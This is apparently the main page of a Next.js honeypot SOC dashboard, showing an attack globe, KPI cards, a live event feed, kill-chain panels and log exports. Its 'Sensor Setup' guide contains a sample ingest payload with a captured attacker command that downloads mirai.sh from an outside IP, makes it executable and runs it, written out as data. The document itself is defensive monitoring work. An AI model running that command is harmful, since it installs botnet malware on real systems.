"use client";

import React, { useEffect, useState, useCallback, useMemo } from "react";
import AttackGlobe3D from "@/components/AttackGlobe3D";
import LiveFeedPanel from "@/components/LiveFeedPanel";
import BehaviorAnalytics from "@/components/BehaviorAnalytics";
import MalwareIntentPanel from "@/components/MalwareIntentPanel";
import MaliciousLogConsole from "@/components/MaliciousLogConsole";
import NodeInspectorModal from "@/components/NodeInspectorModal";
import { AttackEvent, StatsSnapshot } from "@/types/threat";
import {
  ShieldCheck,
  Radio,
  Download,
  Trash2,
  AlertTriangle,
  AlertOctagon,
  Users,
  Activity,
  Server,
  Terminal,
  Gauge,
  Globe2,
  Crosshair,
  FileWarning,
} from "lucide-react";

const API_BASE = process.env.NEXT_PUBLIC_API_URL || "http://localhost:8000";
const WS_URL = process.env.NEXT_PUBLIC_WS_URL || "ws://localhost:8000/ws/attacks";

const DEFAULT_STATS: StatsSnapshot = {
  total_events: 0,
  unique_attackers: 0,
  critical_threats: 0,
  malicious_logs: 0,
  avg_threat_score: 0,
  active_sensors: 0,
  attack_breakdown: [],
  sensors: [],
  top_regions: [],
  target: {
    name: "Sentinel Honeypot Cluster",
    city: "New Delhi",
    country: "India",
    lat: 28.6139,
    lon: 77.209,
    ip: "10.0.0.10",
  },
};

type DashboardTab = "overview" | "logging" | "killchain";

export default function HomePage() {
  const [events, setEvents] = useState<AttackEvent[]>([]);
  const [stats, setStats] = useState<StatsSnapshot>(DEFAULT_STATS);
  const [connected, setConnected] = useState(false);
  const [activeTab, setActiveTab] = useState<DashboardTab>("overview");
  const [focusedEventId, setFocusedEventId] = useState<string | null>(null);
  const [modalEvent, setModalEvent] = useState<AttackEvent | null>(null);
  const [showIngestGuide, setShowIngestGuide] = useState(false);

  useEffect(() => {
    let ws: WebSocket | null = null;
    let reconnectTimer: ReturnType<typeof setTimeout> | null = null;
    let closedByCleanup = false;

    const connect = () => {
      ws = new WebSocket(WS_URL);

      ws.onopen = () => setConnected(true);

      ws.onmessage = (msg) => {
        try {
          const data = JSON.parse(msg.data);
          if (data.type === "init") {
            setStats(data.stats);
            setEvents(data.recent_events || []);
          } else if (data.type === "attack_event") {
            setStats(data.stats);
            setEvents((prev) => [data.event, ...prev].slice(0, 150));
          } else if (data.type === "reset") {
            setStats(data.stats);
            setEvents([]);
            setFocusedEventId(null);
          }
        } catch {
          // ignore malformed frames
        }
      };

      ws.onclose = () => {
        setConnected(false);
        if (!closedByCleanup) {
          reconnectTimer = setTimeout(connect, 2500);
        }
      };

      ws.onerror = () => ws?.close();
    };

    connect();

    return () => {
      closedByCleanup = true;
      if (reconnectTimer) clearTimeout(reconnectTimer);
      ws?.close();
    };
  }, []);

  const clearForensics = useCallback(async () => {
    if (!window.confirm("Clear all stored forensic telemetry records from SQLite?")) {
      return;
    }
    try {
      await fetch(`${API_BASE}/api/events`, { method: "DELETE" });
    } catch {
      // backend unreachable
    }
  }, []);

  // Automatically focus the user-selected event, or fall back to the newest malicious alert / newest event
  const focusedEvent = useMemo(() => {
    if (focusedEventId) {
      const found = events.find((e) => e.id === focusedEventId);
      if (found) return found;
    }
    return events.find((e) => e.logging.is_malicious) || events[0] || null;
  }, [events, focusedEventId]);

  const handleInspectEvent = useCallback((ev: AttackEvent) => {
    setFocusedEventId(ev.id);
    setModalEvent(ev);
  }, []);

  return (
    <main className="enterprise-surface min-h-screen w-full text-slate-900 flex flex-col">
      {/* Enterprise White Top Navigation Bar */}
      <header className="sticky top-0 z-30 border-b border-slate-200 bg-white/95 px-4 py-3 backdrop-blur-md">
        <div className="mx-auto flex max-w-[1680px] flex-wrap items-center justify-between gap-3">
          <div className="flex items-center gap-3">
            <div className="flex h-10 w-10 items-center justify-center rounded-xl bg-blue-600 text-white shadow-sm">
              <ShieldCheck className="h-5 w-5" />
            </div>
            <div>
              <div className="flex items-center gap-2">
                <h1 className="text-base md:text-lg font-bold tracking-tight text-slate-900">
                  Sentinel-Map Enterprise SOC
                </h1>
                <span className="rounded-full bg-blue-50 border border-blue-200 px-2 py-0.5 text-[10px] font-semibold uppercase tracking-wide text-blue-700">
                  Live Telemetry
                </span>
              </div>
              <p className="text-xs text-slate-500">
                Honeypot Threat Map, SIEM Malicious Logging Tracker & Malware Intent / Kill-Chain Platform
              </p>
            </div>
          </div>

          <div className="flex flex-wrap items-center gap-2">
            <div className="flex items-center gap-2 rounded-lg border border-slate-200 bg-slate-50 px-3 py-1.5 text-xs font-medium">
              <Radio
                className={`h-3.5 w-3.5 ${
                  connected ? "text-emerald-600 animate-pulse" : "text-red-500"
                }`}
              />
              <span className={connected ? "text-emerald-700" : "text-red-600"}>
                {connected ? "Stream Connected" : "Reconnecting..."}
              </span>
            </div>

            <button
              onClick={() => setShowIngestGuide((v) => !v)}
              className="inline-flex items-center gap-1.5 rounded-lg border border-slate-200 bg-white px-3 py-1.5 text-xs font-medium text-slate-700 hover:bg-slate-50 transition"
            >
              <Terminal className="h-3.5 w-3.5 text-blue-600" />
              Sensor Setup
            </button>

            <a
              href={`${API_BASE}/api/export/csv`}
              className="inline-flex items-center gap-1.5 rounded-lg border border-slate-200 bg-white px-3 py-1.5 text-xs font-medium text-slate-700 hover:bg-slate-50 transition"
            >
              <Download className="h-3.5 w-3.5 text-slate-500" />
              CSV
            </a>

            <a
              href={`${API_BASE}/api/export/json`}
              target="_blank"
              rel="noreferrer"
              className="inline-flex items-center gap-1.5 rounded-lg border border-slate-200 bg-white px-3 py-1.5 text-xs font-medium text-slate-700 hover:bg-slate-50 transition"
            >
              <Download className="h-3.5 w-3.5 text-slate-500" />
              JSON
            </a>

            <button
              onClick={clearForensics}
              title="Clear forensic database"
              className="rounded-lg border border-slate-200 bg-white p-1.5 text-slate-500 hover:border-red-200 hover:bg-red-50 hover:text-red-600 transition"
            >
              <Trash2 className="h-4 w-4" />
            </button>
          </div>
        </div>
      </header>

      <div className="mx-auto flex w-full max-w-[1680px] flex-1 flex-col gap-3.5 p-3.5 md:p-4">
        {/* Collapsible Live Sensor Integration Guide */}
        {showIngestGuide && (
          <div className="enterprise-card rounded-xl p-4 bg-blue-50/40 border-blue-200">
            <div className="flex items-center justify-between mb-2">
              <h2 className="text-xs font-bold uppercase tracking-wider text-blue-900">
                Connect Real Honeypot Sensors (T-Pot, Cowrie, CandyJar, Azure Runners)
              </h2>
              <button
                onClick={() => setShowIngestGuide(false)}
                className="text-xs font-medium text-blue-700 hover:underline"
              >
                Hide
              </button>
            </div>
            <div className="grid grid-cols-1 lg:grid-cols-2 gap-3 text-xs">
              <div className="rounded-lg border border-slate-200 bg-white p-3">
                <div className="font-semibold text-slate-800 mb-1">
                  1. Direct Sensor Ingest (`POST {API_BASE}/api/ingest`)
                </div>
                <pre className="overflow-x-auto rounded bg-slate-900 p-2.5 text-[11px] font-mono text-slate-100">
{`curl -X POST ${API_BASE}/api/ingest \\
  -H "Content-Type: application/json" \\
  -d '{"src_ip":"20.192.88.103","azure_region":"centralindia","honeypot":"Cowrie","protocol":"SSH","command":"uname -a; wget http://185.220.101.4/mirai.sh -O /tmp/.m && chmod +x /tmp/.m && /tmp/.m"}'`}
                </pre>
              </div>
              <div className="rounded-lg border border-slate-200 bg-white p-3">
                <div className="font-semibold text-slate-800 mb-1">
                  2. Live CandyJar HTTP Honeypot (`http://localhost:8080`)
                </div>
                <pre className="overflow-x-auto rounded bg-slate-900 p-2.5 text-[11px] font-mono text-slate-100">
{`curl -H "X-Azure-Region: eastus" -H "X-Runner-VM: tf-runner-eastus" \\
  http://localhost:8080/api/v1/auth/login`}
                </pre>
              </div>
            </div>
          </div>
        )}

        {/* Executive Dynamic KPI Strip (6 Real-Time Metrics from SQLite) */}
        <div className="grid grid-cols-2 md:grid-cols-3 xl:grid-cols-6 gap-3">
          <div className="enterprise-card rounded-xl p-3.5 flex items-center justify-between">
            <div>
              <p className="text-[10px] font-semibold uppercase tracking-wider text-slate-500">
                Captured Events
              </p>
              <p className="mt-1 text-2xl font-mono font-bold text-slate-900">
                {stats.total_events.toLocaleString()}
              </p>
            </div>
            <div className="rounded-lg bg-blue-50 p-2 text-blue-600">
              <Activity className="h-4 w-4" />
            </div>
          </div>

          <div className="enterprise-card rounded-xl p-3.5 flex items-center justify-between">
            <div>
              <p className="text-[10px] font-semibold uppercase tracking-wider text-slate-500">
                Malicious Log Alerts
              </p>
              <p className="mt-1 text-2xl font-mono font-bold text-red-600">
                {stats.malicious_logs.toLocaleString()}
              </p>
            </div>
            <div className="rounded-lg bg-red-50 p-2 text-red-600">
              <AlertOctagon className="h-4 w-4" />
            </div>
          </div>

          <div className="enterprise-card rounded-xl p-3.5 flex items-center justify-between">
            <div>
              <p className="text-[10px] font-semibold uppercase tracking-wider text-slate-500">
                Critical Threats
              </p>
              <p className="mt-1 text-2xl font-mono font-bold text-amber-600">
                {stats.critical_threats.toLocaleString()}
              </p>
            </div>
            <div className="rounded-lg bg-amber-50 p-2 text-amber-600">
              <AlertTriangle className="h-4 w-4" />
            </div>
          </div>

          <div className="enterprise-card rounded-xl p-3.5 flex items-center justify-between">
            <div>
              <p className="text-[10px] font-semibold uppercase tracking-wider text-slate-500">
                Unique Attackers
              </p>
              <p className="mt-1 text-2xl font-mono font-bold text-slate-900">
                {stats.unique_attackers.toLocaleString()}
              </p>
            </div>
            <div className="rounded-lg bg-indigo-50 p-2 text-indigo-600">
              <Users className="h-4 w-4" />
            </div>
          </div>

          <div className="enterprise-card rounded-xl p-3.5 flex items-center justify-between">
            <div>
              <p className="text-[10px] font-semibold uppercase tracking-wider text-slate-500">
                Avg Threat Score
              </p>
              <p className="mt-1 text-2xl font-mono font-bold text-slate-900">
                {stats.avg_threat_score}
                <span className="text-xs font-normal text-slate-400">/100</span>
              </p>
            </div>
            <div className="rounded-lg bg-violet-50 p-2 text-violet-600">
              <Gauge className="h-4 w-4" />
            </div>
          </div>

          <div className="enterprise-card rounded-xl p-3.5 flex items-center justify-between">
            <div>
              <p className="text-[10px] font-semibold uppercase tracking-wider text-slate-500">
                Active Sensors
              </p>
              <p className="mt-1 text-2xl font-mono font-bold text-emerald-600">
                {stats.active_sensors}
              </p>
            </div>
            <div className="rounded-lg bg-emerald-50 p-2 text-emerald-600">
              <Server className="h-4 w-4" />
            </div>
          </div>
        </div>

        {/* Enterprise Workspace Tab Switcher */}
        <div className="flex flex-wrap items-center justify-between gap-2 border-b border-slate-200 pb-2">
          <div className="inline-flex rounded-xl border border-slate-200 bg-white p-1 shadow-sm">
            <button
              onClick={() => setActiveTab("overview")}
              className={`inline-flex items-center gap-1.5 rounded-lg px-3.5 py-1.5 text-xs font-semibold transition ${
                activeTab === "overview"
                  ? "bg-blue-600 text-white shadow-sm"
                  : "text-slate-600 hover:bg-slate-100 hover:text-slate-900"
              }`}
            >
              <Globe2 className="h-3.5 w-3.5" />
              Command Center
            </button>
            <button
              onClick={() => setActiveTab("killchain")}
              className={`inline-flex items-center gap-1.5 rounded-lg px-3.5 py-1.5 text-xs font-semibold transition ${
                activeTab === "killchain"
                  ? "bg-blue-600 text-white shadow-sm"
                  : "text-slate-600 hover:bg-slate-100 hover:text-slate-900"
              }`}
            >
              <Crosshair className="h-3.5 w-3.5" />
              Malware Intent & Kill-Chain
            </button>
            <button
              onClick={() => setActiveTab("logging")}
              className={`inline-flex items-center gap-1.5 rounded-lg px-3.5 py-1.5 text-xs font-semibold transition ${
                activeTab === "logging"
                  ? "bg-blue-600 text-white shadow-sm"
                  : "text-slate-600 hover:bg-slate-100 hover:text-slate-900"
              }`}
            >
              <FileWarning className="h-3.5 w-3.5" />
              Logging & Malicious Alerts
              {stats.malicious_logs > 0 && (
                <span
                  className={`rounded-full px-1.5 py-0.5 text-[10px] font-mono ${
                    activeTab === "logging"
                      ? "bg-white/20 text-white"
                      : "bg-red-100 text-red-700"
                  }`}
                >
                  {stats.malicious_logs}
                </span>
              )}
            </button>
          </div>
        </div>

        {/* TAB 1: Command Center Overview */}
        {activeTab === "overview" && (
          <>
            <div className="grid grid-cols-1 lg:grid-cols-12 gap-3.5 min-h-[500px]">
              <div className="lg:col-span-8 xl:col-span-9 min-h-[480px]">
                <AttackGlobe3D
                  events={events}
                  target={stats.target}
                  onSelectEvent={handleInspectEvent}
                />
              </div>
              <div className="lg:col-span-4 xl:col-span-3 max-h-[560px] lg:max-h-[560px]">
                <LiveFeedPanel
                  events={events}
                  onSelectEvent={(ev) => setFocusedEventId(ev.id)}
                />
              </div>
            </div>

            {/* Live Step-by-Step Malware Intent & Damage Panel */}
            <MalwareIntentPanel event={focusedEvent} />

            {/* Dynamic Behavior, Sensor & Region Breakdown */}
            <BehaviorAnalytics stats={stats} />
          </>
        )}

        {/* TAB 2: Malware Kill-Chain & Intent Lab */}
        {activeTab === "killchain" && (
          <div className="grid grid-cols-1 lg:grid-cols-12 gap-3.5">
            <div className="lg:col-span-4 max-h-[680px]">
              <LiveFeedPanel
                events={events}
                onSelectEvent={(ev) => setFocusedEventId(ev.id)}
              />
            </div>
            <div className="lg:col-span-8 space-y-3.5">
              <MalwareIntentPanel event={focusedEvent} />
              <BehaviorAnalytics stats={stats} />
            </div>
          </div>
        )}

        {/* TAB 3: Full SIEM Logging & Malicious Alert Console */}
        {activeTab === "logging" && (
          <div className="space-y-3.5">
            <MaliciousLogConsole
              events={events}
              onSelectEvent={handleInspectEvent}
            />
            <BehaviorAnalytics stats={stats} />
          </div>
        )}
      </div>

      {/* Forensic Node Inspector Modal */}
      <NodeInspectorModal
        event={modalEvent}
        onClose={() => setModalEvent(null)}
      />
    </main>
  );
}
